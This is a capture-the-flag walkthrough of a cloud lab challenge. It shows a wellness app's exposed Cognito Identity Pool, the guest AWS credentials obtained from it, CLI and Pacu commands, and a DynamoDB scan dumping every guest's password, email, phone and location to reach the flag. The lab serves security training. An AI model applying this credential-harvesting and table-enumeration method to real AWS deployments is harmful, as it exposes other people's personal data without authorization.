![1](1.png)

![2](challange.png)

link: http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/

# site
![3](3.png)

and 

### app.js
```
// Byte Lotus Wellness â€” guest dashboard
//
// No login screen on purpose: every visitor gets "free" AWS guest
// credentials from our Cognito Identity Pool so we can save wellness
// preferences without the friction of an account.

const IDENTITY_POOL_ID = "us-east-1:836c0949-292d-485b-b532-52d5ca7bb688";
const AWS_REGION = "us-east-1";
const TABLE_NAME = "complimentary-GuestWellnessProfiles";





AWS.config.region = AWS_REGION;
AWS.config.credentials = new AWS.CognitoIdentityCredentials({
  IdentityPoolId: IDENTITY_POOL_ID,
});

function guestId() {
  let id = localStorage.getItem("byteLotusGuestId");
  if (!id) {
    // First visit: hand out a throwaway guest id, same as checking in.
    id = "guest-" + Math.random().toString(36).slice(2, 10);
    localStorage.setItem("byteLotusGuestId", id);
  }
  return id;
}

function renderDashboard(item) {
  const el = document.getElementById("dashboard");
  if (!item) {
    el.textContent = "Welcome! We don't have wellness data for you yet â€” check back after your first spa visit.";
    return;
  }
  el.textContent = [
    "Name: " + (item.name ? item.name.S : "â€”"),
    "Loyalty notes: " + (item.notes ? item.notes.S : "â€”"),
  ].join("\n");
}

AWS.config.credentials.get(function (err) {
  if (err) {
    console.error("Could not fetch guest credentials:", err);
    return;
  }

  const dynamodb = new AWS.DynamoDB({ region: AWS_REGION });
  dynamodb.getItem(
    {
      TableName: TABLE_NAME,
      Key: { guest_id: { S: guestId() } },
    },
    function (err, data) {
      if (err) {
        console.error("Could not load dashboard:", err);
        return;
      }
      renderDashboard(data.Item);
    }
  );
});
```

## aws credentials
![4](4.png)
got aws creds.
```sh
{
	"Credentials": {
		"AccessKeyId": "ASIAU2VYTBG",
		"Expiration": 1785392462,
		"SecretKey": "RkrgsyQ5r5flGVamaaSC2aOb",
		"SessionToken": "IQoJb3JpZ2luX2VjEMb//////////wEaCXVzLWVhc3QtMSJHMEUCIQDbei6OtfrLLlVulK0kBJP0+saeAjtPvstWh6vNlAZQygIgVXa5q0t2a5rCpcSJiAoibtBUNWlggDxD16yzvEQQwhMqtwUIjv//////////ARAAGgwzMzIxNzMzNDcyNDgiDII91d50j84RlkKgxiqLBQjzcau20Y0dCwTHTm857BAl9oosSmE4L/qwVzaGQ6zfqgfDYlTlDuG7hDgZBKZ3b9SLr7tCpJHqqfsaU9nb4+lZCETqft23Dcarr6trihRxPPaU1imIMCzxGPf3Iy/CzBICU1aoZyn4v4zNVUxDysPuR1C8hrIKwUUwwXDJOHzJ/ASACQnFEMr9hkNd6CFkKU3JsMrl/TFCIhZyYTZAmY11OprAW29pxCOtTXTlIuDqxDBeCaO3Xf2LTlnXjPca405ar1HU6DvlDvWk8Ppk16xQCu2c/pJ7tzASIuD8ZM2q/mzDvgpAAPphW8PeDmaFhEMN2Na/MqQpMgtSaoLfxCs4YWNw+jMxyVFCOTOl7oYus2O9br0E7KnZzoeubu/reQzt4msIhvofSAO7J3c8lVM0fxCucJKo9JvhIfCOhaSMYov1vQxeahOW+nrZkEhq/jDBGD7uD1EvQLUkGLnXmAbTYZoRNhLYcJjbJvlYqB0yD4w+6HUkMm87ltu2lIH5ltDzc5dVwP3aRwP3ILUTcL2xfUtx5gzWCLfFkpKtxtF41RGgrdyZ5BLxsq/3yxEehxk9OTIcbxWpctzEGasnXxrKYnj4ttAQ34t7+SMneYt86UmN861Ih3enc23TmHShiuKOfrAo3v1xZMR2qFfMdtRYEdUoHQh8uupa"
	},
	"IdentityId": "us-east-1:4d571309-b0d6-c129-7312-4059be63f6d0"
}
```

## pacu
### aws creds configure
```sh
(pacu) ┌─[✗]─[mayomacam@parrot]─[~/Videos/pacu]
└──╼ $aws configure
AWS Access Key ID [None]: ASIAU2VYTB
AWS Secret Access Key [None]: RkrgsyQ5r5f
Default region name [None]: us-east-1
Default output format [None]: json
```

and also set table data:
```sh
aws cognito-identity get-id --identity-pool-id us-east-1:836c0949-292d-485b-b532-52d5ca7bb688 --region us-east-1
```

and set aws creds too.
```sh
Pacu (hackerholiday:consistensy) > aws dynamodb list-tables

An error occurred (ExpiredTokenException) when calling the ListTables operation: The security token included in the request is expired
```

well key got expired.
Let's try one more time.

```sh
{
	"Credentials": {
		"AccessKeyId": "ASIAU2VYT",
		"Expiration": 1785396434,
		"SecretKey": "ZgoEBSTUNo6X+OGpuURi",
		"SessionToken": "IQoJb3JpZ2luX2VjEMf//////////wEaCXVzLWVhc3QtMSJGMEQCIBEattb+Bcfbmw0OGI4x9WDgR2PUF1aDdueolk9xSHsGAiAPf31fusYPB62QmXvNLaRWcpZgWb3+0cXOK88xU+Gu7yq3BQiQ//////////8BEAAaDDMzMjE3MzM0NzI0OCIMk1s2R1otJsMfj1sBKosFMA9M+C3BCdRor8oMspYIJdsrJvaL5ROuI1VCFoxGrgklDNn7l0vJzlJvkmDOQemFVM2QeTuQ2epnRUVTdGG8PmKlxok3n5uEGa4AzhvGu2DKYyadz2qJbE4adMRkVzYdEP45rN7iz8fKGz3p3+jkI/kgOJ8AQ5840rvhM0qCfBy6sW1DwnJ83nKqRzmLEdUdkK+DBgDKLjwXpP33UVyLGM9k9f4ywrTxsGWS9Zh7yQ30n9llWQaVKOzlB7BLqi57sNfanKe0WZObYaIy1ZC5uez7s9zJMVcjsp5CY6GaJZJwgGoaukOcFHFYTuKOtNJsqeUnSMexxFCSb5X5N9EtbUyfv6gM3ETvcVDaILXdnaOaTt5XMZqiT8aaUkER8NCoAK53ZB9l5LICcF9VdG27Q8Yu0mxPrOxcEH6+fUuOALp8YYeSApePcaIeYTv6snPrbArpZHzQIipGtYt/z28nvYvxTe3fFj6jsHuO2206fHfgl9WdS0veB+5I+y6lD+CaHWm+ke6PBipc9OxVOeXJpsV5h"
	},
	"IdentityId": "us-east-1:4d571309-b0d6-c129-7312-4059be63f6d0"
}
```

let's replace session token and other values.

![6](6.png)
and got details about other users.
```sh
{
    "Items": [
        {
            "password": {
                "S": "digitaldetox2026"
            },
            "location": {
                "S": "25.2055,55.2733"
            },
            "notes": {
                "S": "Booked the quiet room for his \"digital detox.\" Checked email twice since writing that."
            },
            "guest_id": {
                "S": "guest-vibe"
            },
            "email": {
                "S": "vibe@hackerholidays.thm"
            },
            "phone": {
                "S": "+1-555-0193"
            },
            "name": {
                "S": "Vibe (Move Fast & Break Things)"
            }
        },
        {
            "password": {
                "S": "sunkissed88"
            },
            "location": {
                "S": "25.2048,55.2708"
            },
            "notes": {
                "S": "Posted 47 times in three days. Wants everything tagged #ByteLotus for the algorithm."
            },
            "guest_id": {
                "S": "guest-lambo"
            },
            "email": {
                "S": "lambo@hackerholidays.thm"
            },
            "phone": {
                "S": "+1-555-0142"
            },
            "name": {
                "S": "Lambo (@0xMia)"
            }
        },
        {
            "password": {
                "S": "escalation_only"
            },
            "location": {
                "S": "25.2048,55.2708"
            },
            "notes": {
                "S": "If you're reading this, the wellness app's guest role can read every profile, not just its own. THM{fr33!}"
            },
            "guest_id": {
                "S": "guest-vip-042"
            },
            "email": {
                "S": "vip042@hackerholidays.thm"
            },
            "phone": {
                "S": "+1-555-0100"
            },
            "name": {
                "S": "Guest VIP-042"
            }
        },
        {
            "password": {
                "S": "haveyoutriedrestarting"
            },
            "location": {
                "S": "25.2030,55.2690"
            },
            "notes": {
                "S": "Filed three tickets about this app. All closed as \"resolved\" by VERA."
            },
            "guest_id": {
                "S": "guest-patch"
            },
            "email": {
                "S": "patch@hackerholidays.thm"
            },
            "phone": {
                "S": "+1-555-0159"
            },
            "name": {
                "S": "Patch (Have You Tried Turning It Off)"
            }
        },
        {
            "password": {
                "S": "notmykeys1"
            },
            "location": {
                "S": "25.2011,55.2701"
            },
            "notes": {
                "S": "Checks his portfolio 34 times a day. Brought three devices for \"redundancy.\""
            },
            "guest_id": {
                "S": "guest-ponzi"
            },
            "email": {
                "S": "ponzi@hackerholidays.thm"
            },
            "phone": {
                "S": "+1-555-0187"
            },
            "name": {
                "S": "Ponzi (Satoshi_Probably)"
            }
        }
    ],
    "Count": 5,
    "ScannedCount": 5,
    "ConsumedCapacity": null
}
```



and got flag.
```sh
            "notes": {
                "S": "If you're reading this, the wellness app's guest role can read every profile, not just its own. THM{fr33!}"
```




